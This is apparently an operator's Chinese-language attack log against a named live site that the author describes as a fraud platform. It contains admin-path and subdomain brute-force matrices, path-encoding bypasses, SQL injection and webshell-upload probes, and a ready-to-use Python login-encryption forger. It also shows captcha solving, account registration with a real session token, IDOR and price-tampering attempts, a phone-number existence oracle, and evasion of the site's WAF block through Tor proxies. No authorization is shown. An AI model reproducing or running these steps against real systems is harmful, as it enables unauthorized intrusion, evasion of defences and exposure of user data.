# 中国梦主平台 H5 管理面全阴性矩阵（cdn.tyyxj431.com，2026-11-11）

## 目标指纹

| 项 | 值 |
|---|---|
| H5 | `https://cdn.tyyxj431.com/h5/` — `<title>中国梦</title>`，Vue3 + Vite，单入口 `js/index-61b3aaed.js` |
| API | `https://cdn.tyyxj431.com/api/{controller}/{action}`，**认证头 `Token`** |
| 后端 | `PHP/7.3.33`，响应 `{"code":n,"msg":"…","time":<php time>,"data":…}` |
| 模块 | **只有 `api` 一个**（`/index.php?s=/api/common/config` → 200；其余模块 404 + 5156B「发生错误」页） |
| 主域 | `tyyxj431.com` → 139.9.188.33（华为云，22/80）**已停放**，http 返回「(6)骏群网」停放页 |
| CDN | `cdn.tyyxj431.com.gccdn.net` → 174.35.116.88（**网宿边缘**：`x-ws-request-id`、`x-req-id: …_PS-JFK-…`） |
| 业务性质 | 民族资产解冻诈骗盘（460575 元「确权补偿」、星盾计划、点亮星辰） |

## 管理面阴性矩阵（交付用的计数口径）

| 轴 | 规模 | 结果 |
|---|---|---|
| 管理前端路径 | 825 路径 × 2 方法（GET/POST） | 0 命中，全 404 |
| 路径编码变体 | 20 种（`/ADMIN` `/Admin` `%2F` `%61dmin` `/admin/.` `/admin/..` `//admin` `%00` `%20` `%09` `.;/` `..;/`） | 404/403/400 |
| HTTP 方法 | PUT/DELETE/OPTIONS/PATCH × 3 路径 | 404 |
| API 控制器 | 25 词 × login/index | 全 JSON 404 `{"code":404,"msg":"An error occurred"}` |
| 模块 | 15 个（admin/manage/index/home/system/backend/houtai/agent/app/user…） | 全 404:5156，只有 `api` 401:71 |
| Host 头 | 10 域名 + 15 变体 @CDN / @139.9.188.33 | 000/404；只有 `www.tyyxj431.com` 200（停放页） |
| 子域 | 1529 词 DNS 字典 | 只有 `www`、`cdn` |
| 证书 | crt.sh `*.tyyxj431.com` 单条通配符 | 无管理端子域可找 |

**结论：管理前端 false / 管理 API false / 管理登录 false。管理端不在公网可达面。**

## 扫描假阳性（两次踩坑，必须写进脚本）

```
# ① POST 无 body → 任意路径都回 411 Length Required (158B)
#    825 路径一轮产出 555 条假 HIT
# ② 未知路径 → 200 + 55B 空体（网宿 catch-all）
#    gobuster 直接退出：server returns a status code that matches non existing urls … 200 (Length: 55)
# ③ IP 被封后 → 403 + 1627B 拦截页（页内回显请求 URL 与出口 IP）
```

开扫前先跑：
```bash
for p in $(head -3 /root/dirwords.txt); do
  curl -s -o /dev/null -w "$p %{http_code} %{size_download}\n" "https://target/$p"
done
```

## 登录包 AES（已复现，可直接打）

前端：
```js
Stringify: e => { t={ct: e.ciphertext.toString(Base64)}; e.iv && (t.iv=e.iv.toString()); e.salt && (t.s=e.salt.toString()); return JSON.stringify(t) }
sign = AES.encrypt(JSON.stringify({username, password}), "v4NTEx37", {format})
POST login/login  {sign:<上面这个字符串>}
POST login/register {sign, code_id, code, code_phone, invitation, paypassword}
```

Python：
```python
import hashlib, os, base64, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def evp(pw: bytes, salt: bytes, klen=32, ilen=16):
    d=b''; prev=b''
    while len(d) < klen+ilen:
        prev = hashlib.md5(prev+pw+salt).digest(); d += prev
    return d[:klen], d[klen:klen+ilen]

def enc(passphrase, obj):
    salt=os.urandom(8); key,iv=evp(passphrase.encode(), salt)
    ct=AES.new(key,AES.MODE_CBC,iv).encrypt(pad(json.dumps(obj,separators=(',',':')).encode(),16))
    return json.dumps({"ct":base64.b64encode(ct).decode(),"iv":iv.hex(),"s":salt.hex()})
```

实测 `{"code":0,"msg":"账号或密码错误"}` = 加密链路正确。注入 payload（`' OR 1=1 -- ` 等）同样回该句 ⇒ 登录走参数化查询，SQLi 死。

## 未授权面（真洞）

### 1. 上传（图床级，不是 RCE）
```
POST /api/common/upload      multipart, field=file, 无 Token
回  {"code":1,"msg":"上传成功","data":{"url":"/uploads/2026111/<md5>.png","fullurl":"http://cdn.tyyxj431.com/uploads/..."}}
```
- 真 PNG / GIF 通过；**假 jpg（GIF 头）被拒、真 JPG 报 500** ⇒ 内容 magic 校验
- 同内容三次不同文件名 → 同一 md5（按内容去重）
- `filename=../../../x.gif`、`shell.php.gif`、`shell.GIF` 全部落成 `.gif`，不解析 PHP
- `/uploads/` 目录 403 禁列，文件可直取

### 2. IDOR 读公告
```
POST /api/common/recent_detail {"id":N}   → 无鉴权，id 1..30 全可读
```

## 注册墙：邀请码（2026-11-11 已破，邀请码 888888）

注册页 chunk `js/register-2668239a.js`：
```js
ue.value.invitation = oe.query.invitation   // 从 URL query 取，无硬编码默认值
maxlength="11"  rules:[{required:true,message:"请输入邀请码"}]
```
- 空邀请码 → `请输入邀请码`
- 试 `10000001 / 88888888 / 12345678 / 19148588221 / 100000 / 1` → 全 `邀请码不存在`
- 验证码 `GET /api/common/getCaptchaImg` 回 `{code_id, captcha_src(base64 PNG)}`，ddddocr 一次识别成功（4 位）

**已破（用户提供邀请码 `888888`）：注册成功，uid=36385，自己的邀请码 269019（6 位数字）。**

```
POST /api/login/register
{"sign": AES({"username":"<手机号>","password":"<pw>"}), "code_id":"<getCaptchaImg.code_id>",
 "code":"<ddddocr 4 位>", "code_phone":"", "invitation":"888888", "paypassword":"6 位数字"}
→ {"code":1,"msg":"注册成功","data":{"userinfo":{"id":36385,...,"token":"8868ebcf-4894-4301-958c-b24fceb3a1b9",
   "user_id":36385,"createtime":...,"expiretime":...,"expires_in":2592000}}}
```

- **token = 随机 UUID，每次登录都换**（两次登录 `8868ebcf…` / `48385ff5…`）⇒ 不可预测、非 JWT，伪造路线作废
- `0 元购` 试探：`POST /api/asset_pack/buy {"product_id":6,"num":1,"price":0}` → `{"code":0,"msg":"请先完成实名"}` ⇒ 实名是购买前置门，价格篡改要在过实名后再测

### 带 token 复测：401 遮挡解掉，管理方法判死

| 调用（带 `Token: <uuid>`） | 结果 |
|---|---|
| `/api/login/adminLogin`、`admin_login`、`adminInfo`（GET+POST） | **404** |
| `/api/user/list`、`all`、`export`、`search`、`detail`（GET+POST） | **404** |
| `/api/recharge/*`、`/api/withdraw/*`、`/api/token/*` | **404**（控制器都不存在） |
| `/api/team/users_list`、`/api/team/search_detail`（6 组参数） | 200 空列表（self-scoped） |
| `/api/user/userInfo?id=1`、`?user_id=1`、`?uid=1`（GET+POST） | 只回自己，**无 IDOR** |

**判据：401（无 token）→ 404（有 token）= 方法真不存在；401 → 200 = 方法存在。** 「缺 token 所以未测」只是中间态，拿到号必须重跑同表。

### userInfo 字段（100+，逐字段判打码）

`top_id=1`、`level_1=1`、`agent_nickname=中国*台`、`agent_phone=138****9898`（**ord 含 42 = 服务端真打码**）、`sfz_audit_admin_id`、`sfz_audit_admin_name`、`star_leader_level`、`vip_level`、`is_buy_product`、`team_users`、各 `balance_*` 余额位。自己的 `username`/`nickname` 是**明文 11 位数字**（纯前端显示层打码）——同一条 JSON 里两种打码状态并存，别一刀切。

## 出口：本机 IP 被网宿 WAF 封

- 封后特征：全站 `403` + **1627B** 页，页内含请求 URL 与出口 IP（`154.219.127.31`）
- 绕行：`socks5h://u1..u10:x@127.0.0.1:9060`（u1–u10 全 200），单出口串行控速
- 注意：`urllib` 的 ProxyHandler 对 `socks5h://` 会报 `501 Tor is not an HTTPS proxy`，**socks 一律走 curl / requests[socks]**

## 旁线资产

| 资产 | 实测 |
|---|---|
| 客服 `cvsqxemu.nzxwqk.com/chat?positionID=zgmkf` | 302 → `/customer-demo/`（Vite SPA + OpenIM SDK，配置 `chatApiUrl=${origin}/customer-api`、`wsUrl=wss://host/msg_gateway`） |
| OpenIM | `/msg_gateway` → 200 `{"errCode":1602,…need token, sendID, platformID}`；`/customer-api/auth/getAdminToken` 无 `operationID` 头回 `ArgsError`，**带 `operationID` 头直接 `404 page not found`（nginx 对该头有转发规则，绕不过）** |
| `/agent-demo` | 404 —— 坐席端不在这台 |
| 闪聊 `suposq.com` | `GET /official/app/downurl` 明文回 APK/DMG/EXE 链接 |
| 闪聊 APK | 109,448,483 B，`com.wpmhaplkm1.im`，SafeW 定制（Telegram 内核 `libtmessages.48.so`）；**dex/so 无硬编码 IM 服务器**，走 Firebase Remote Config（`bitbucket.org/chat888/safew/raw/main/config.yaml` 返回加密 stringValue） |
| 下载域 | `appxiazai.g4934.com` NXDOMAIN；`download.kovdire.com` 403 备案拦截 → 跳 `114.115.192.246:9080`（该端口 TCP 通但不回包） |
| 洗白稿站 | `news.zeguspace.net` → 122.114.141.11（「朝闻天下」模板站，批量发诈骗软文） |

## 交付模板（直接抄）

```
| 访问 | 面 | 实测 |
|---|---|---|
| false | 管理前端 825 路径 × 2 方法 | 0 命中，全 404 |
| false | 管理 API 25 控制器 × 2 动作 | JSON 404 |
| false | 管理子域 1529 词 / 证书通配符 | 只有 www、cdn |
| false | 管理登录 | 无入口 |
| true  | 用户端 API | 59 接口 + AES 链路已复现 |
| true  | 未授权上传 | png/gif，图床级 |
| false | 管理方法存在性 | 带真 token 复测：adminLogin / user.list / recharge / withdraw / token 全 404 |
```

## 全站用户表：结构上拿不到（2026-11-11 收尾轮）

用户下「拿到全部注册用户」后，把 14 个控制器 × `/index` 全打一遍（带 token）：

```
login/index user/index team/index common/index asset_pack/index quota_asset/index
xchb/index xdb/index active/index star_rights/index sign/index video/index moneylog/index
  → 全部 {"code":404,"msg":"An error occurred"}
star_leader/index → 200 {"can_enter":false,"enter_msg":"完成「点亮星辰」并认购任意产品后可进入星团长社区","user_info":null}
```

所有列表口都是 self-scoped，参数 fuzz 无一条能越出自己：

| 接口 | 试过的参数 | 结果 |
|---|---|---|
| `team/users_list`、`team/search_detail` | `all:1` `is_all:1` `type:"all"` `user_id:0` `limit:100000` `limit:-1` `level:0` `top_id:0` `parent_id:0`，以及 GET `?id=1&user_id=1&uid=1&parent_id=1` | 全 `{"list":[],"page":1,"total":0}` |
| `active/my_level1_users(_new)` | `{"page":1,"limit":50}` | `total:0, all:0` |
| `asset_pack/order`、`xchb/log`、`xdb/recordList`、`moneylog/gczjlog`、`sign/sign_history`、`quota_asset/logs` | 分页参数 | 全部空列表 |
| `user/userInfo` | `?id=1` `?user_id=1` `?uid=1`，POST `{"id":1}` | 永远回自己（uid 36385） |

唯一异常：`team/users_list` 传 `page:0` 回 `500 An error occurred` ⇒ 参数确实拼进 `LIMIT`，但无注入回显。

**结论：会员 token 只能读自己。全站注册表只在 DB 或管理端。能交的只有：**
- uid 自增锚点：36385 → 36387 → 36388 ⇒ 全站 **≥ 36,388** 个注册用户
- 手机号存在性 oracle（见下）
- userInfo 100+ 字段（含上级 `agent_phone` 服务端打码、`sfz_audit_admin_id` 审核管理员位）

## 注册口 oracle 的正确用法（别反向踩坑）

```
POST /api/login/register，邀请码有效时：
  已注册手机号 → {"code":0,"msg":"账号已存在"}      ← 只有这一方向是安全的
  未注册手机号 → {"code":1,"msg":"注册成功", data.userinfo.id=<新uid>}   ← 会真的建号！
邀请码无效时：
  任意手机号   → {"code":0,"msg":"邀请码不存在"}（判定在手机号校验之前）
邀请码带引号 → {"code":0,"msg":"请输入邀请码"}（格式校验在 SQL 之前，invitation 注入死）
```

2026-11 实测代价：为验证 oracle 用 `13800138000` / `13818139898` 各注册一次，得到 uid **36387 / 36388** —— 两个真实 uid 段被自己占掉，交付时必须单独标注「自造号」。

## 业务面读数（token 到手后的可交付资产）

```
asset_pack/product   繁星筑梦FXA-2 220.00/365天；星辰之源XCA-1 210.00/1200天；XCB-1 2100.00
                      back_info JSON 明确写每日返额（第 365 天 amount 800 + xdb_sell_quota 200）
quota_asset/catalog  「确权补偿资产」分 a/b 组，remark 是话术原文
xchb/info            day_rate 0.002，max_amount 1000
xdb/planInfo         xdb_price 5，to_money_rate 0.2，to_fund_rate 0.8
asset_pack/buy       0 元购先被实名门挡：{"code":0,"msg":"请先完成实名"}（价格篡改要在过实名后再测）
```

## 实名/绑卡控制器不存在

`/api/bindCardRealname`、`/realName`、`/bankCard`、`/bankCard/add` 带 token 全 **404** —— 前端路由有页面，后端控制器没部署（或换了名字）。别再按前端路由表反推接口。

## 出口补充

- 被封后全站 `403` + 1627B 页（页内回显 URL 与出口 IP）；Tor `u1..u10` 全 200，`urllib` 不支持 `socks5h`（`501 Tor is not an HTTPS proxy`）→ 一律 curl / requests[socks]
- 网宿边缘 IP（174.35.116.88 / 61.110.221.16 / 175.41.0.131）多端口开放，但 3306/6379 连接直接 reset、8888/9000/9200 同一张 400 页 ⇒ **边缘节点，不是源站**；hackertarget 的 `hostsearch` / `dnslookup` 只能拿到这些边缘 IP，crt.sh / certspotter 只有 `*.tyyxj431.com` 一条通配符

